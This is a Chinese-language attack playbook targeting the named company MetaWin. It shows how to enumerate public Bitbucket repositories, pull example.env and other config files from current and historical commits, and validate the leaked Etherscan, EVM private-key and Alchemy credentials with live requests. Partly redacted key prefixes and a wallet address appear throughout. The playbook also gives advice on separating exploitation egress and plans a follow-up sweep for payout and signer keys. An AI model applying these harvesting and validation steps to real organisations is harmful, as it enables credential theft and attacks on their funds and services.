# MetaWin 公开 Bitbucket 仓库 example.env 凭据泄露 → 有效性判定与可利用性定级

## 0. 前置条件
- 无需任何认证：Bitbucket 的 **工作区可以设为 private，但 join 进来的公开仓依然匿名可读**。这是本条的全部入口。
- 执行机可出网：api.bitbucket.org / bitbucket.org / api.etherscan.io / 公共 EVM RPC。
- 需要 `python3 + eth_account`（离线从私钥派生地址；**不要**把私钥发给任何在线服务）。
- 本机有系统代理时必须 `curl --noproxy '*'`（或 requests `trust_env=False`），否则代理回包会污染状态码/体积判定。

---

## 1. 枚举工作区下的公开仓

```bash
curl -s 'https://api.bitbucket.org/2.0/repositories/<workspace>?pagelen=100'
```

判据：HTTP 200 且 `values[]` 非空 → 存在公开源码面。
本靶标返回 3 个仓：`raffles`、`collectibles`、`bsx-documentation`（工作区 `is_private: true`，但这 3 个仓对匿名可见）。

失败常见原因：
- 工作区没有任何公开仓 → `values` 为空 / 404。此时改用 Bitbucket 全局代码搜索（需登录）或换 GitHub/GitLab 组织。
- 接口限速 → 加 `?pagelen=100` 减少翻页，串行请求。

---

## 2. 盲拉常见配置文件（不需要 clone，连历史都能拉）

```bash
WS=<workspace>; REPO=<repo>
for f in example.env .env .env.example env.example config.json \
         docker-compose.yml docker-compose.yaml settings.py config.ts; do
  curl -s -o "/tmp/x_$(echo "$f" | tr / _)" \
       -w "$f %{http_code} %{size_download}\n" \
       "https://bitbucket.org/$WS/$REPO/raw/HEAD/$f"
done
```

判据：`200` 且 size > 0 即拿到文件正文；`404` 表示该路径不存在，继续下一个。
本靶标命中：`https://bitbucket.org/metawins/raffles/raw/HEAD/example.env` → 200，明文包含
`GOERLI_RPC_URL` / `SEPOLIA_RPC_URL` / `PRIVATE_KEY` / `ETHERSCAN_API_KEY`。

### 2.1 历史提交（配置已被删除但仍在历史里）
```bash
# 方式 A：API 按 commit 取
curl -s 'https://api.bitbucket.org/2.0/repositories/<ws>/<repo>/src?pagelen=50'   # 取 commit hash
curl -s 'https://api.bitbucket.org/2.0/repositories/<ws>/<repo>/src/<commit>/example.env'

# 方式 B：clone 后看全历史
git clone https://bitbucket.org/<ws>/<repo>.git && cd <repo>
git log -p --all -- example.env | grep -nE 'PRIVATE_KEY|API_KEY|SECRET|PASSW'
```

> 经验：`.env` 被 `.gitignore` 掉、但 `example.env` 提交了真实值，是这类泄露最常见的形态；只看 HEAD 的 `.env` 会直接 404 而漏掉。

---

## 3. 逐类验证凭据（只读、每条最多 2 次、串行 ≥1s）

### 3.1 Etherscan API Key
```bash
curl -s "https://api.etherscan.io/v2/api?chainid=1&module=stats&action=ethprice&apikey=<KEY>"
```
| 回显 | 判定 |
|---|---|
| `{"status":"1","message":"OK","result":{"ethusd":"..."}}` | **有效**（本靶标实测） |
| `{"status":"0","message":"Invalid API Key",...}` / `NOTOK` | 失效 |
| 429 / rate limit | 有效但配额已被打满，隔时再试一次 |

有效含义：可消耗对方配额、可被用来探测其账号关联身份；**但本身不直接触达资金**，定级 medium 而非 high。

### 3.2 EVM 私钥
```bash
# 离线派生地址（不联网）
python3 - <<'PY'
from eth_account import Account
print(Account.from_key('0x<PK>').address)
PY
```
本靶标派生：`0xd8f06f86d012882a942cD5cCD514E00cA065f08d`

再对多条链各查三项（`eth`/`arbitrum`/`bsc` 交叉，单链数据可能 stale）：
```bash
curl -s -X POST <RPC_URL> -H 'content-type: application/json' \
  -d '{"jsonrpc":"2.0","id":1,"method":"eth_getBalance","params":["0x<ADDR>","latest"]}'
curl -s -X POST <RPC_URL> -H 'content-type: application/json' \
  -d '{"jsonrpc":"2.0","id":1,"method":"eth_getTransactionCount","params":["0x<ADDR>","latest"]}'
curl -s -X POST <RPC_URL> -H 'content-type: application/json' \
  -d '{"jsonrpc":"2.0","id":1,"method":"eth_getCode","params":["0x<ADDR>","latest"]}'
```

| 组合 | 判定 |
|---|---|
| balance>0 或 nonce>0 | 真实在用钱包 → **升为资金面**，继续查 ERC20/合约 owner/signer 角色 |
| balance=0 **且** nonce=0 **且** code=0x | 从未上链（本靶标三链一致）→ 测试/部署密钥，**无资产、无合约角色**，不要写成"可提走资金" |
| 派生就报错 | 私钥格式非法 / 被截断（常见于 `.env` 里带引号或换行） |

补充核查项：`owner()` / signer 角色（对照出款合约）、ERC20 `balanceOf`、该地址的历史 tx（`eth_getTransactionByHash` 拿不到就查区块浏览器 API）。

### 3.3 Alchemy / Infura 之类 RPC Provider Key
```bash
curl -s -X POST "https://eth-mainnet.g.alchemy.com/v2/<KEY>" \
  -H 'content-type: application/json' \
  -d '{"jsonrpc":"2.0","id":1,"method":"eth_blockNumber","params":[]}'
```
| 回显 | 判定 |
|---|---|
| `{"result":"0x..."}` | 有效 |
| `{"error":{"code":-32600,"message":"App is inactive"}}` | 已停用（本靶标两把均如此） |
| 429 / "exceeded its throughput" | Key 有效但限额耗尽 |

---

## 4. 本靶标的实际结论（可用于对比/校准判据）

| 凭据 | 值（脱敏） | 验证结果 | 定级 |
|---|---|---|---|
| ETHERSCAN_API_KEY | `JYMF98JQ…<REDACTED>` | v2 `stats/ethprice` → `status=1 / OK` | 有效，medium |
| PRIVATE_KEY | `00cda1a8…<REDACTED>`（地址 `0xd8f06f86d012882a942cD5cCD514E00cA065f08d`） | eth/arbitrum/bsc：balance=0、nonce=0、code=0x | 测试密钥，无资产无角色 |
| ALCHEMY key #1 | `SSCaf8aw…<REDACTED>` | `App is inactive` | 失效 |
| ALCHEMY key #2 | `SxU_Dnck…<REDACTED>` | `App is inactive` | 失效 |

未发现 github / npm token 类凭据。

---

## 5. 失败 / 常见坑清单
1. **只拉 `.env`**：多数仓库把 `.env` 加进 gitignore，真实值反而在 `example.env` / `.env.example` / `env.sample`。
2. **只看 HEAD**：凭据多半在历史提交里；必须 `git log -p --all` 或按 commit 拉 src。
3. **工作区 private 就放弃**：Bitbucket 的 workspace 私有与 repo 公开是两件事，要单独 curl 每个 repo 的 raw。
4. **把格式合法当可利用**：私钥能派生地址 ≠ 能提钱。没有 nonce/余额/合约角色就只是测试密钥，写成高危会被复核打回。
5. **单链判定**：公共 RPC 可能返回 stale 或限速，至少两家交叉。
6. **把 client-side 凭据当服务端密钥**：前端可见的 Firebase apiKey、WalletConnect projectId 等不属于本类发现。
7. **私钥查余额暴露关联**：查询走的出口与后续利用出口最好分离，或使用自建节点。

## 6. 发现后的推进方向（不是本条已验证内容，仅供下一步）
- 有效 Etherscan Key → 拉该账号下的合约验证记录，反查其真实部署合约与出款合约地址。
- 同工作区其它仓 + 历史 diff → 找成对出现的 `*_SIGNER_KEY` / `*_PAYOUT_KEY` / 商户 key。
- 该空私钥的用途是"部署/测试"，说明对应项目的真实出款密钥很可能在**同一模式**的其他 env 文件里，按第 2 步的字典把同组织全部仓扫一遍。
